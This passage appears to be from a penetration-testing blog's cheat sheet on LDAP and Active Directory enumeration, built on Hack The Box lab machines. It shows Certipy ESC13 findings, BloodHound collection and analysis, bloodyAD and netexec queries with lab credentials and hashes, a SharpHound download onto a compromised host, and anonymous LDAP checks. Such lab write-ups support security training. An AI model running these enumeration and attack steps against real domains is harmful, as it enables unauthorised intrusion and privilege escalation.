[*] Successfully retrieved CA configuration for 'ping-DC1-CA'
[*] Checking web enrollment for CA 'ping-DC1-CA' @ 'dc1.ping.htb'
[!] Error checking web enrollment: timed out
[!] Use -debug to print a stacktrace
[!] Error checking web enrollment: timed out
[!] Use -debug to print a stacktrace
[*] Enumeration output:
Certificate Authorities
  0
    CA Name                             : ping-DC1-CA
    DNS Name                            : dc1.ping.htb
    Certificate Subject                 : CN=ping-DC1-CA, DC=ping, DC=htb
    Certificate Serial Number           : 6F8E726EEFA64B894CE82D498BC27632
    Certificate Validity Start          : 2026-04-20 18:54:41+00:00
    Certificate Validity End            : 2126-04-20 19:04:41+00:00
    Web Enrollment
      HTTP
        Enabled                         : False
      HTTPS
        Enabled                         : False
    User Specified SAN                  : Disabled
    Request Disposition                 : Issue
    Enforce Encryption for Requests     : Enabled
    Active Policy                       : CertificateAuthority_MicrosoftDefault.Policy
    Permissions
      Owner                             : PING.HTB\Administrators
      Access Rights
        ManageCa                        : PING.HTB\Administrators
                                          PING.HTB\Domain Admins
                                          PING.HTB\Enterprise Admins
        ManageCertificates              : PING.HTB\Administrators
                                          PING.HTB\Domain Admins
                                          PING.HTB\Enterprise Admins
        Enroll                          : PING.HTB\Authenticated Users
Certificate Templates
  0
    Template Name                       : TemporaryWinRM
    Display Name                        : Temporary WinRM
    Certificate Authorities             : ping-DC1-CA
    Enabled                             : True
    Client Authentication               : True
    Enrollment Agent                    : False
    Any Purpose                         : False
    Enrollee Supplies Subject           : False
    Certificate Name Flag               : SubjectAltRequireUpn
                                          SubjectRequireDirectoryPath
    Enrollment Flag                     : IncludeSymmetricAlgorithms
                                          PublishToDs
                                          AutoEnrollment
    Private Key Flag                    : ExportableKey
    Extended Key Usage                  : Client Authentication
                                          Secure Email
                                          Encrypting File System
    Requires Manager Approval           : False
    Requires Key Archival               : False
    Authorized Signatures Required      : 0
    Schema Version                      : 2
    Validity Period                     : 1 year
    Renewal Period                      : 6 weeks
    Minimum RSA Key Length              : 2048
    Template Created                    : 2025-12-23T17:19:28+00:00
    Template Last Modified              : 2025-12-27T21:12:15+00:00
    Issuance Policies                   : 1.3.6.1.4.1.311.21.8.5808481.4086498.12600997.2067446.8927163.214.489503.1996623
    Linked Groups                       : CN=TempWinRMAccess,CN=Users,DC=ping,DC=htb
    Permissions
      Enrollment Permissions
        Enrollment Rights               : PING.HTB\Domain Admins
                                          PING.HTB\Domain Users
                                          PING.HTB\Enterprise Admins
      Object Control Permissions
        Owner                           : PING.HTB\Administrator
        Full Control Principals         : PING.HTB\Domain Admins
                                          PING.HTB\Enterprise Admins
        Write Owner Principals          : PING.HTB\Domain Admins
                                          PING.HTB\Enterprise Admins
        Write Dacl Principals           : PING.HTB\Domain Admins
                                          PING.HTB\Enterprise Admins
        Write Property Enroll           : PING.HTB\Domain Admins
                                          PING.HTB\Domain Users
                                          PING.HTB\Enterprise Admins
    [+] User Enrollable Principals      : PING.HTB\Domain Users
    [!] Vulnerabilities
      ESC13                             : Template allows client authentication and issuance policy is linked to group 'CN=TempWinRMAccess,CN=Users,DC=ping,DC=htb'.
```

![expand](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/09/d003c6ff7b8f3bed.png)

For tips on how to exploit the various ESC attacks, the [Certipy Wiki](https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation) is a fantastic resource.

## BloodHound

### Background

[BloodHound](https://specterops.io/bloodhound-community-edition/) is a tool from SpecterOps for mapping the relationships in an Active Directory domain. Objects like users, groups, computers, and GPOs are nodes in a graph, and the relationships between them are the edges. Some edges are simple, like a user being a member of a group. Others are permissions that can be abused, like a user with `GenericAll` over another user, or a group that can read a gMSA password.

The value in BloodHound is seeing how the permissions chain together. It can be very hard to spot looking at raw LDAP data, and it jumps right out in the graph.

There are two parts. A collector pulls the data from the domain, mostly over LDAP, and saves it as JSON files, typically in a Zip archive. Then I’ll upload that archive into the BloodHound application, which loads it into a graph database and provides a web GUI for searching and running queries.

The current version is BloodHound Community Edition (CE), which replaced the original (now called BloodHound Legacy) in 2023. The data formats are different, so the collector has to match the version of BloodHound that will ingest it.

### Collection

To collect the data, there are many collectors out there. From Linux, I have been using [RustHound-CE](https://github.com/g0h4n/RustHound-CE) a lot lately. For example, on [HTB: Checkpoint](https://0xdf.gitlab.io/2026/10/24/htb-checkpoint.html#bloodhound) (in this case using Kerberos auth):

```rust
oxdf@hacky$ kinit alex.turner
Password for alex.turner@CHECKPOINT.HTB: 
oxdf@hacky$ rusthound-ce --domain checkpoint.htb -k -f DC01.checkpoint.htb --zip
---------------------------------------------------
Initializing RustHound-CE at 19:42:14 on 10/17/26
Powered by @g0h4n_0
---------------------------------------------------

[2026-10-17T19:42:14Z INFO  rusthound_ce] Verbosity level: Info
[2026-10-17T19:42:14Z INFO  rusthound_ce] Collection method: All
[2026-10-17T19:42:14Z INFO  rusthound_ce::ldap] Connected to CHECKPOINT.HTB Active Directory!
[2026-10-17T19:42:14Z INFO  rusthound_ce::ldap] Starting data collection...
[2026-10-17T19:42:14Z INFO  rusthound_ce::ldap] Ldap filter : (objectClass=*)
[2026-10-17T19:42:14Z INFO  rusthound_ce::ldap] All data collected for NamingContext DC=checkpoint,DC=htb
[2026-10-17T19:42:14Z INFO  rusthound_ce::ldap] Ldap filter : (objectClass=*)
[2026-10-17T19:42:15Z INFO  rusthound_ce::ldap] All data collected for NamingContext CN=Configuration,DC=checkpoint,DC=htb
[2026-10-17T19:42:15Z INFO  rusthound_ce::ldap] Ldap filter : (objectClass=*)
[2026-10-17T19:42:16Z INFO  rusthound_ce::ldap] All data collected for NamingContext CN=Schema,CN=Configuration,DC=checkpoint,DC=htb
[2026-10-17T19:42:16Z INFO  rusthound_ce::ldap] Ldap filter : (objectClass=*)
[2026-10-17T19:42:16Z INFO  rusthound_ce::ldap] All data collected for NamingContext DC=DomainDnsZones,DC=checkpoint,DC=htb
[2026-10-17T19:42:16Z INFO  rusthound_ce::ldap] Ldap filter : (objectClass=*)
[2026-10-17T19:42:16Z INFO  rusthound_ce::ldap] All data collected for NamingContext DC=ForestDnsZones,DC=checkpoint,DC=htb
[2026-10-17T19:42:16Z INFO  rusthound_ce::api] Starting the LDAP objects parsing...
[2026-10-17T19:42:16Z INFO  rusthound_ce::api] Parsing LDAP objects finished!
[2026-10-17T19:42:16Z INFO  rusthound_ce::json::checker] Starting checker to replace some values...
[2026-10-17T19:42:16Z INFO  rusthound_ce::json::checker] Checking and replacing some values finished!
[2026-10-17T19:42:16Z INFO  rusthound_ce::json::maker::common] 18 users parsed!
[2026-10-17T19:42:16Z INFO  rusthound_ce::json::maker::common] 70 groups parsed!
[2026-10-17T19:42:16Z INFO  rusthound_ce::json::maker::common] 1 computer parsed!
[2026-10-17T19:42:16Z INFO  rusthound_ce::json::maker::common] 8 ous parsed!
[2026-10-17T19:42:16Z INFO  rusthound_ce::json::maker::common] 1 domains parsed!
[2026-10-17T19:42:16Z INFO  rusthound_ce::json::maker::common] 2 gpos parsed!
[2026-10-17T19:42:16Z INFO  rusthound_ce::json::maker::common] 73 containers parsed!
[2026-10-17T19:42:16Z INFO  rusthound_ce::json::maker::common] .//20261017194216_checkpoint-htb_rusthound-ce.zip created!

RustHound-CE Enumeration Completed at 19:42:16 on 10/17/26! Happy Graphing!
```

![expand](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/09/d003c6ff7b8f3bed.png)

`netexec` has a collector built in as well (shown on [HTB: Certificate](https://0xdf.gitlab.io/2025/10/04/htb-certificate.html#bloodhound)):

```css
oxdf@hacky$ netexec ldap dc01.certificate.htb -u sara.b -p Blink182 --bloodhound -c ALL --dns-server 10.10.11.71
LDAP        10.10.11.71     389    DC01             [*] Windows 10 / Server 2019 Build 17763 (name:DC01) (domain:certificate.htb) (signing:None) (channel binding:Never)
LDAP        10.10.11.71     389    DC01             [+] certificate.htb\sara.b:Blink182 
LDAP        10.10.11.71     389    DC01             Resolved collection methods: localadmin, group, trusts, psremote, container, acl, rdp, session, dcom, objectprops
LDAP        10.10.11.71     389    DC01             Done in 0M 18S
LDAP        10.10.11.71     389    DC01             Compressing output into /home/oxdf/.nxc/logs/DC01_10.10.11.71_2025-06-06_174832_bloodhound.zip
```

There is also a stand-alone Python collector, [BloodHound.py](https://github.com/dirkjanm/bloodhound.py). The default branch only produces data for BloodHound Legacy, so for CE I’ll need the `bloodhound-ce` branch.

If I don’t have credentials, but have a shell on a Windows host as an Active Directory user, I can run the Windows `SharpHound.exe` collector (as I showed on [HTB: Eighteen](https://0xdf.gitlab.io/2026/04/11/htb-eighteen.html#active-directory)):

```
evil-winrm-py PS C:\programdata> wget http://10.10.14.61/SharpHound.exe -outfile sh.exe
evil-winrm-py PS C:\programdata> .\sh.exe -c all
2026-04-08T21:29:20.4954961-07:00|INFORMATION|This version of SharpHound is compatible with the 5.0.0 Release of BloodHound
2026-04-08T21:29:20.6978229-07:00|INFORMATION|Resolved Collection Methods: Group, LocalAdmin, GPOLocalGroup, Session, LoggedOn, Trusts, ACL, Container, RDP, ObjectProps, DCOM, SPNTargets, PSRemote, UserRights, CARegistry, DCRegistry, CertServices, LdapServices, WebClientService, SmbInfo, NTLMRegistry
2026-04-08T21:29:20.7463509-07:00|INFORMATION|Initializing SharpHound at 9:29 PM on 4/8/2026
2026-04-08T21:29:20.9056006-07:00|INFORMATION|Resolved current domain to eighteen.htb
2026-04-08T21:29:32.2257883-07:00|INFORMATION|Flags: Group, LocalAdmin, GPOLocalGroup, Session, LoggedOn, Trusts, ACL, Container, RDP, ObjectProps, DCOM, SPNTargets, PSRemote, UserRights, CARegistry, DCRegistry, CertServices, LdapServices, WebClientService, SmbInfo, NTLMRegistry
2026-04-08T21:29:32.3529066-07:00|INFORMATION|Beginning LDAP search for eighteen.htb
2026-04-08T21:29:32.5552238-07:00|INFORMATION|[CommonLib ACLProc]Building GUID Cache for EIGHTEEN.HTB
2026-04-08T21:29:32.5552238-07:00|INFORMATION|[CommonLib ACLProc]Building GUID Cache for EIGHTEEN.HTB
2026-04-08T21:29:32.5592428-07:00|INFORMATION|[CommonLib ACLProc]Building GUID Cache for EIGHTEEN.HTB
2026-04-08T21:29:32.5750573-07:00|INFORMATION|[CommonLib ACLProc]Building GUID Cache for EIGHTEEN.HTB
2026-04-08T21:29:32.5750573-07:00|INFORMATION|[CommonLib ACLProc]Building GUID Cache for EIGHTEEN.HTB
2026-04-08T21:29:32.5770674-07:00|INFORMATION|[CommonLib ACLProc]Building GUID Cache for EIGHTEEN.HTB
2026-04-08T21:29:32.5888660-07:00|INFORMATION|[CommonLib ACLProc]Building GUID Cache for EIGHTEEN.HTB
2026-04-08T21:29:32.5908777-07:00|INFORMATION|[CommonLib ACLProc]Building GUID Cache for EIGHTEEN.HTB
2026-04-08T21:29:32.5986566-07:00|INFORMATION|[CommonLib ACLProc]Building GUID Cache for EIGHTEEN.HTB
2026-04-08T21:29:32.6026769-07:00|INFORMATION|[CommonLib ACLProc]Building GUID Cache for EIGHTEEN.HTB
2026-04-08T21:29:32.6066952-07:00|INFORMATION|[CommonLib ACLProc]Building GUID Cache for EIGHTEEN.HTB
2026-04-08T21:29:32.6087047-07:00|INFORMATION|[CommonLib ACLProc]Building GUID Cache for EIGHTEEN.HTB
2026-04-08T21:29:32.6169943-07:00|INFORMATION|[CommonLib ACLProc]Building GUID Cache for EIGHTEEN.HTB
2026-04-08T21:29:33.1505273-07:00|INFORMATION|[CommonLib ACLProc]Building GUID Cache for EIGHTEEN.HTB
2026-04-08T21:29:33.1545472-07:00|INFORMATION|[CommonLib ACLProc]Building GUID Cache for EIGHTEEN.HTB
2026-04-08T21:29:33.3464017-07:00|INFORMATION|[CommonLib ACLProc]Building GUID Cache for EIGHTEEN.HTB
2026-04-08T21:29:33.3544474-07:00|INFORMATION|[CommonLib ACLProc]Building GUID Cache for EIGHTEEN.HTB
2026-04-08T21:29:33.3662566-07:00|INFORMATION|[CommonLib ACLProc]Building GUID Cache for EIGHTEEN.HTB
2026-04-08T21:29:33.3662566-07:00|INFORMATION|[CommonLib ACLProc]Building GUID Cache for EIGHTEEN.HTB
2026-04-08T21:29:33.3800713-07:00|INFORMATION|[CommonLib ACLProc]Building GUID Cache for EIGHTEEN.HTB
2026-04-08T21:29:33.3938881-07:00|INFORMATION|[CommonLib ACLProc]Building GUID Cache for EIGHTEEN.HTB
2026-04-08T21:29:33.3958989-07:00|INFORMATION|[CommonLib ACLProc]Building GUID Cache for EIGHTEEN.HTB
2026-04-08T21:29:33.4077009-07:00|INFORMATION|[CommonLib ACLProc]Building GUID Cache for EIGHTEEN.HTB
2026-04-08T21:29:33.4097139-07:00|INFORMATION|[CommonLib ACLProc]Building GUID Cache for EIGHTEEN.HTB
2026-04-08T21:29:33.4255439-07:00|INFORMATION|[CommonLib ACLProc]Building GUID Cache for EIGHTEEN.HTB
2026-04-08T21:29:33.4255439-07:00|INFORMATION|[CommonLib ACLProc]Building GUID Cache for EIGHTEEN.HTB
2026-04-08T21:29:33.4393527-07:00|INFORMATION|[CommonLib ACLProc]Building GUID Cache for EIGHTEEN.HTB
2026-04-08T21:29:33.4393527-07:00|INFORMATION|[CommonLib ACLProc]Building GUID Cache for EIGHTEEN.HTB
2026-04-08T21:29:33.4511501-07:00|INFORMATION|[CommonLib ACLProc]Building GUID Cache for EIGHTEEN.HTB
2026-04-08T21:29:33.4531614-07:00|INFORMATION|[CommonLib ACLProc]Building GUID Cache for EIGHTEEN.HTB
2026-04-08T21:29:33.4652206-07:00|INFORMATION|[CommonLib ACLProc]Building GUID Cache for EIGHTEEN.HTB
2026-04-08T21:29:33.4669713-07:00|INFORMATION|[CommonLib ACLProc]Building GUID Cache for EIGHTEEN.HTB
2026-04-08T21:29:33.4770168-07:00|INFORMATION|[CommonLib ACLProc]Building GUID Cache for EIGHTEEN.HTB
2026-04-08T21:29:33.4790242-07:00|INFORMATION|[CommonLib ACLProc]Building GUID Cache for EIGHTEEN.HTB
2026-04-08T21:29:33.4888140-07:00|INFORMATION|[CommonLib ACLProc]Building GUID Cache for EIGHTEEN.HTB
2026-04-08T21:29:33.5224631-07:00|INFORMATION|[CommonLib ACLProc]Building GUID Cache for EIGHTEEN.HTB
2026-04-08T21:29:33.5264815-07:00|INFORMATION|[CommonLib ACLProc]Building GUID Cache for EIGHTEEN.HTB
2026-04-08T21:29:33.5561036-07:00|INFORMATION|Beginning LDAP search for eighteen.htb Configuration NC
2026-04-08T21:29:33.8642771-07:00|INFORMATION|[CommonLib ACLProc]Building GUID Cache for EIGHTEEN.HTB
2026-04-08T21:29:33.8662871-07:00|INFORMATION|[CommonLib ACLProc]Building GUID Cache for EIGHTEEN.HTB
2026-04-08T21:29:33.8763324-07:00|INFORMATION|[CommonLib ACLProc]Building GUID Cache for EIGHTEEN.HTB
2026-04-08T21:29:33.8841144-07:00|INFORMATION|[CommonLib ACLProc]Building GUID Cache for EIGHTEEN.HTB
2026-04-08T21:29:33.9064530-07:00|INFORMATION|[CommonLib ACLProc]Building GUID Cache for EIGHTEEN.HTB
2026-04-08T21:29:33.9157376-07:00|INFORMATION|[CommonLib ACLProc]Building GUID Cache for EIGHTEEN.HTB
2026-04-08T21:29:33.9157376-07:00|INFORMATION|[CommonLib ACLProc]Building GUID Cache for EIGHTEEN.HTB
2026-04-08T21:29:33.9197550-07:00|INFORMATION|[CommonLib ACLProc]Building GUID Cache for EIGHTEEN.HTB
2026-04-08T21:29:33.9631787-07:00|INFORMATION|[CommonLib ACLProc]Building GUID Cache for EIGHTEEN.HTB
2026-04-08T21:29:33.9631787-07:00|INFORMATION|[CommonLib ACLProc]Building GUID Cache for EIGHTEEN.HTB
2026-04-08T21:29:33.9651861-07:00|INFORMATION|[CommonLib ACLProc]Building GUID Cache for EIGHTEEN.HTB
2026-04-08T21:29:33.9651861-07:00|INFORMATION|[CommonLib ACLProc]Building GUID Cache for EIGHTEEN.HTB
2026-04-08T21:29:33.9671941-07:00|INFORMATION|[CommonLib ACLProc]Building GUID Cache for EIGHTEEN.HTB
2026-04-08T21:29:35.5950257-07:00|INFORMATION|Producer has finished, closing LDAP channel
2026-04-08T21:29:35.7319068-07:00|INFORMATION|LDAP channel closed, waiting for consumers
2026-04-08T21:29:41.5232250-07:00|INFORMATION|Consumers finished, closing output channel
Closing writers
2026-04-08T21:29:41.5568987-07:00|INFORMATION|Output channel closed, waiting for output task to complete
2026-04-08T21:29:41.7104926-07:00|INFORMATION|Status: 318 objects finished (+318 35.33333)/s -- Using 69 MB RAM
2026-04-08T21:29:41.7104926-07:00|INFORMATION|Enumeration finished in 00:00:09.3744354
2026-04-08T21:29:41.8059605-07:00|INFORMATION|Saving cache with stats: 17 ID to type mappings.
 0 name to SID mappings.
 1 machine sid mappings.
 3 sid to domain mappings.
 0 global catalog mappings.
2026-04-08T21:29:41.8458122-07:00|INFORMATION|SharpHound Enumeration Completed at 9:29 PM on 4/8/2026! Happy Graphing!
```

![expand](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/09/d003c6ff7b8f3bed.png)

Typically any user can see the same information about the domain, so most times it isn’t necessary to re-collect BloodHound data from each new compromised user. That said, there are rare occasions where a different user can see more, so it isn’t crazy to recollect when the next step isn’t obvious.

### Graph Installation

I like to use the Docker Compose setup that SpecterOps provides. It runs three containers, the BloodHound application, a Postgres database for the application data, and a Neo4j database for the graph. The only requirement is [Docker](https://docs.docker.com/engine/install/) with the Compose plugin.

I’ll make a directory for it and download the `docker-compose.yml` file from the BloodHound GitHub repo:

```bash
oxdf@hacky$ mkdir /opt/BloodHound-CE-docker && cd /opt/BloodHound-CE-docker
oxdf@hacky$ curl -sLO https://raw.githubusercontent.com/SpecterOps/BloodHound/main/examples/docker-compose/docker-compose.yml
```

To start it, I’ll run `docker compose up` from that directory, setting `BLOODHOUND_PORT` to change the port the web GUI listens on:

```
oxdf@hacky$ BLOODHOUND_PORT=8888 docker compose up
```

I set the port to 8888 because by default it runs on 8080, which is also where my Burp Proxy listens.

The first run will take a few minutes to pull the images. This runs in the foreground, showing the logs from all three containers. Adding `-d` will run it in the background instead.

On the very first start, BloodHound generates a random password for the admin user and prints it in the logs. If I missed it (or started with `-d`), I can find it with:

```
oxdf@hacky$ docker compose logs bloodhound | grep -i "initial password"
```

The GUI is at `http://localhost:8888/ui/login`. I’ll log in as admin with that password, and it will force me to set a new one.

To stop it, I’ll Ctrl-c in the terminal where it’s running, or from another terminal in the same directory:

```
oxdf@hacky$ docker compose down
```

The data is stored in Docker volumes, so it will still be there the next time I start it.

To update to the latest version, I’ll pull the new images and start it again:

```
oxdf@hacky$ docker compose pull
```

### Graph Analysis

#### Outbound Control

I’ll upload the zip output from the BloodHound collector at Administration -> File Ingest -> Upload File(s).

Then (after giving it a few seconds to load), I’ll find users I’ve compromised in the search:

![BloodHound search tab with j.ar typed in, matching J.ARBUCKLE@GARFIELD.HTB](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/11/38d879aaee5de1d6.png)

![BloodHound search tab with j.ar typed in, matching J.ARBUCKLE@GARFIELD.HTB](https://pub-4caceed5c57c4466b559b0834d2806c9.r2.dev/img/ldap-cheat-sheet-38d879aaee5d.webp)

I can right click on the node and select “Add to owned”, and it will now display with a skull:

![BloodHound user node for J.ARBUCKLE@GARFIELD.HTB with the skull icon marking it as owned](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/11/ed7c07c924e92574.png)

![BloodHound user node for J.ARBUCKLE@GARFIELD.HTB with the skull icon marking it as owned](https://pub-4caceed5c57c4466b559b0834d2806c9.r2.dev/img/ldap-cheat-sheet-ed7c07c924e9.webp)

Clicking on an object will bring up the sidebar with details:

![BloodHound sidebar showing Object Information for L.WILSON\_ADM@GARFIELD.HTB](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/11/a33022ed427ec1c2.png)

![BloodHound sidebar showing Object Information for L.WILSON\_ADM@GARFIELD.HTB](https://pub-4caceed5c57c4466b559b0834d2806c9.r2.dev/img/ldap-cheat-sheet-a33022ed427e.webp)

The primary thing I look for is Outbound Object Control, and clicking on it updates the graph:

![BloodHound graph after clicking Outbound Object Control for L.WILSON\_ADM, showing ForceChangePassword over RODC01 and membership in Tier 1, which has AddSelf over RODC Administrators](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/11/1a688e3b952a721d.png)

![BloodHound graph after clicking Outbound Object Control for L.WILSON\_ADM, showing ForceChangePassword over RODC01 and membership in Tier 1, which has AddSelf over RODC Administrators](https://pub-4caceed5c57c4466b559b0834d2806c9.r2.dev/img/ldap-cheat-sheet-1a688e3b952a.webp)

Clicking on an edge such as `AddSelf` provides details and exploitation instructions (typically from both Windows and Linux):

![BloodHound edge details for AddSelf from Tier 1 to RODC Administrators, with the Linux Abuse section expanded](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/11/191ecc1c23ec9d79.png)

![BloodHound edge details for AddSelf from Tier 1 to RODC Administrators, with the Linux Abuse section expanded](https://pub-4caceed5c57c4466b559b0834d2806c9.r2.dev/img/ldap-cheat-sheet-191ecc1c23ec.webp)

#### Cypher

The Cypher tab at the top allows for putting in custom [Cypher](https://neo4j.com/docs/cypher-manual/current/introduction/) queries. This is the query language for the backend Neo4j database behind BloodHound. For example, in [HTB: PingPong](https://0xdf.gitlab.io/2026/11/21/htb-pingpong.html#bloodhound) I’ll show the connection between an ADCS certificate template and a group linked by IssuancePolicy:

![BloodHound Cypher query linking certificate templates to groups through issuance policies, showing TemporaryWinRM extended by the WinRM issuance policy, which links to the TempWinRMAccess group](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/11/4f6eeac57972a0bf.png)

![BloodHound Cypher query linking certificate templates to groups through issuance policies, showing TemporaryWinRM extended by the WinRM issuance policy, which links to the TempWinRMAccess group](https://pub-4caceed5c57c4466b559b0834d2806c9.r2.dev/img/htb-pingpong-4f6eeac57972.webp)

There are also many pre-drafted “Saved Queries”:

![BloodHound Cypher tab showing the Saved Queries list for Active Directory](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/11/0fd08fdbd6671983.png)

![BloodHound Cypher tab showing the Saved Queries list for Active Directory](https://pub-4caceed5c57c4466b559b0834d2806c9.r2.dev/img/ldap-cheat-sheet-0fd08fdbd667.webp)

## Writable Objects

`bloodyAD` has a `get writable` command that will find all the objects that the authenticated user has some kind of write permission over. This will find ACEs that may not show up as an edge in BloodHound Collection.

The standard AD user will have four items show up:

```css
oxdf@hacky$ KRB5CCNAME=c.roberts.ccache bloodyAD --host DC1.ping.htb -d ping.htb -k get writable

distinguishedName: CN=S-1-5-11,CN=ForeignSecurityPrincipals,DC=ping,DC=htb
permission: WRITE

distinguishedName: CN=C.Roberts,CN=Users,DC=ping,DC=htb
permission: WRITE

distinguishedName: DC=ping.htb,CN=MicrosoftDNS,DC=DomainDnsZones,DC=ping,DC=htb
permission: CREATE_CHILD

distinguishedName: DC=_msdcs.ping.htb,CN=MicrosoftDNS,DC=ForestDnsZones,DC=ping,DC=htb
permission: CREATE_CHILD
```

-   `CN=S-1-5-11,CN=ForeignSecurityPrincipals`: `S-1-5-11` is Authenticated Users. `bloodyAD` reports this object as writable on almost every domain.
-   `CN=C.Roberts,CN=Users`: By default, users can edit some attributes on their own account (personal information, phone numbers and similar) through SELF permissions.
-   The `ping.htb` and `_msdcs.ping.htb` DNS zones (`CREATE_CHILD`): by default, any authenticated user can create new DNS records in AD-integrated zones. It’s the basis of ADIDNS spoofing or relay tricks, but it isn’t a misconfiguration.

If anything else shows up, it’s worth investigating. Seeing `WRITE` permission doesn’t give details about what the user can write on that object. The `--detail` flag will show each attribute that can be written. The output can be quite long, but the interesting parts can be useful. For example, from [HTB: Haze](https://0xdf.gitlab.io/2025/06/28/htb-haze.html#acl-identification-shortcuts):

```css
oxdf@hacky$ bloodyAD --host DC01.haze.htb -d haze.htb -u mark.adams -p Ld@p_Auth_Sp1unk@2k24 get writable --detail

distinguishedName: CN=S-1-5-11,CN=ForeignSecurityPrincipals,DC=haze,DC=htb
url: WRITE
wWWHomePage: WRITE

distinguishedName: CN=Mark Adams,CN=Users,DC=haze,DC=htb
thumbnailPhoto: WRITE
pager: WRITE
mobile: WRITE
homePhone: WRITE
userSMIMECertificate: WRITE
msDS-ExternalDirectoryObjectId: WRITE
...[snip]...

distinguishedName: CN=Haze-IT-Backup,CN=Managed Service Accounts,DC=haze,DC=htb
msDS-GroupMSAMembership: WRITE
```

## Object Enumeration

To see everything on a single object, `netexec` has `--query`, which takes an LDAP filter and a list of attributes to return. An empty string for the attributes returns all of them. For example, in [HTB: Scepter](https://0xdf.gitlab.io/2025/07/19/htb-scepter.html#find-hbrown):

```ruby
oxdf@hacky$ netexec ldap scepter.htb -u d.baker -H 18b5fb0d99e7a475316213c15b6f22ce --query "(sAMAccountName=h.brown)" ""
LDAP        10.10.11.65     389    DC01             [*] Windows 10 / Server 2019 Build 17763 (name:DC01) (domain:scepter.htb)
LDAP        10.10.11.65     389    DC01             [+] scepter.htb\d.baker:18b5fb0d99e7a475316213c15b6f22ce 
LDAP        10.10.11.65     389    DC01             [+] Response for object: CN=h.brown,CN=Users,DC=scepter,DC=htb
LDAP        10.10.11.65     389    DC01             objectClass          top
LDAP        10.10.11.65     389    DC01                                  person
LDAP        10.10.11.65     389    DC01                                  organizationalPerson
LDAP        10.10.11.65     389    DC01                                  user
LDAP        10.10.11.65     389    DC01             cn                   h.brown
...[snip]...
LDAP        10.10.11.65     389    DC01             memberOf             CN=CMS,CN=Users,DC=scepter,DC=htb
LDAP        10.10.11.65     389    DC01                                  CN=Helpdesk Admins,CN=Users,DC=scepter,DC=htb
LDAP        10.10.11.65     389    DC01                                  CN=Protected Users,CN=Users,DC=scepter,DC=htb
LDAP        10.10.11.65     389    DC01                                  CN=Remote Management Users,CN=Builtin,DC=scepter,DC=htb
...[snip]...
LDAP        10.10.11.65     389    DC01             userAccountControl   66048
...[snip]...
LDAP        10.10.11.65     389    DC01             sAMAccountName       h.brown
LDAP        10.10.11.65     389    DC01             sAMAccountType       805306368
LDAP        10.10.11.65     389    DC01             userPrincipalName    h.brown@scepter.htb
LDAP        10.10.11.65     389    DC01             objectCategory       CN=Person,CN=Schema,CN=Configuration,DC=scepter,DC=htb
LDAP        10.10.11.65     389    DC01             altSecurityIdentities X509:<RFC822>h.brown@scepter.htb
...[snip]...
```

I’m looking for anything that isn’t on a default user. Here it’s the `altSecurityIdentities` attribute, which ends up being the key to the next step.

`bloodyAD` does the same thing with `get object`, which takes a `sAMAccountName` or a full distinguished name. The output can be quite verbose. When I know what I’m looking for, `--attr` limits the output to just that attribute, such as here in [HTB: Scepter](https://0xdf.gitlab.io/2025/07/19/htb-scepter.html#find-hbrown):

```ruby
oxdf@hacky$ bloodyAD --host dc01.scepter.htb -d scepter.htb -u a.carter -p Welcome1 get object h.brown --attr altSecurityIdentities

distinguishedName: CN=h.brown,CN=Users,DC=scepter,DC=htb
altSecurityIdentities: X509:<RFC822>h.brown@scepter.htb
```

I can also just fall back on `grep` such as in [HTB: Mirage](https://0xdf.gitlab.io/2025/11/22/htb-mirage.html#show-account-status), where I am interested in the disabled status of an account:

```
oxdf@hacky$ bloodyAD -d mirage.htb --host DC01.mirage.htb -u mark.bbond -p 1day@atime -k get object javier.mmarshall | grep -a -e userAccountControl -e logonHours
logonHours: 
userAccountControl: ACCOUNTDISABLE; NORMAL_ACCOUNT; DONT_EXPIRE_PASSWORD
```

## Without Creds

Everything above assumes I have a valid account on the domain. Without one, there’s typically not much LDAP will give, but it’s a quick check, and when it does work it can provide a full list of users or more.

With no auth a domain controller will return some basic information about itself, including the naming contexts, which gives the base DN for the domain. `ldapsearch` with `-x` for simple authentication (and no username or password, making it an anonymous bind) and `-s base` will ask about the root of the directory:

```
oxdf@hacky$ ldapsearch -H ldap://dc01.manager.htb -x -s base namingcontexts
# extended LDIF
#
# LDAPv3
# base <> (default) with scope baseObject
# filter: (objectclass=*)
# requesting: namingcontexts 
#

#
dn:
namingcontexts: DC=manager,DC=htb
namingcontexts: CN=Configuration,DC=manager,DC=htb
namingcontexts: CN=Schema,CN=Configuration,DC=manager,DC=htb
namingcontexts: DC=DomainDnsZones,DC=manager,DC=htb
namingcontexts: DC=ForestDnsZones,DC=manager,DC=htb

# search result
search: 2
result: 0 Success

# numResponses: 2
# numEntries: 1
```

The first one, `DC=manager,DC=htb`, is the domain.

With the base DN, I’ll try to dump everything under it using `-b`. Most of the time, it returns an error saying that it requires auth:

```
oxdf@hacky$ ldapsearch -H ldap://dc01.manager.htb -x -b "DC=manager,DC=htb"
# extended LDIF
#
# LDAPv3
# base <DC=manager,DC=htb> with scope subtree
# filter: (objectclass=*)
# requesting: ALL
#

# search result
search: 2
result: 1 Operations error
text: 000004DC: LdapErr: DSID-0C090CF4, comment: In order to perform this opera
 tion a successful bind must be completed on the connection., data 0, v4563

# numResponses: 1
```

Rarely the domain is configured to allow anonymous access, and the same command returns every object. `netexec` can do the same thing with an empty username and password. In [HTB: Baby](https://0xdf.gitlab.io/2025/09/19/htb-baby.html#ldap---tcp-389), that returns all the objects in the domain:

```css
oxdf@hacky$ netexec ldap BABYDC.baby.vl -u '' -p '' --query "(objectClass=*)" "" | grep "Response for object:"
LDAP                     10.129.20.55    389    BABYDC           [+] Response for object: DC=baby,DC=vl
LDAP                     10.129.20.55    389    BABYDC           [+] Response for object: CN=Administrator,CN=Users,DC=baby,DC=vl
LDAP                     10.129.20.55    389    BABYDC           [+] Response for object: CN=Guest,CN=Users,DC=baby,DC=vl
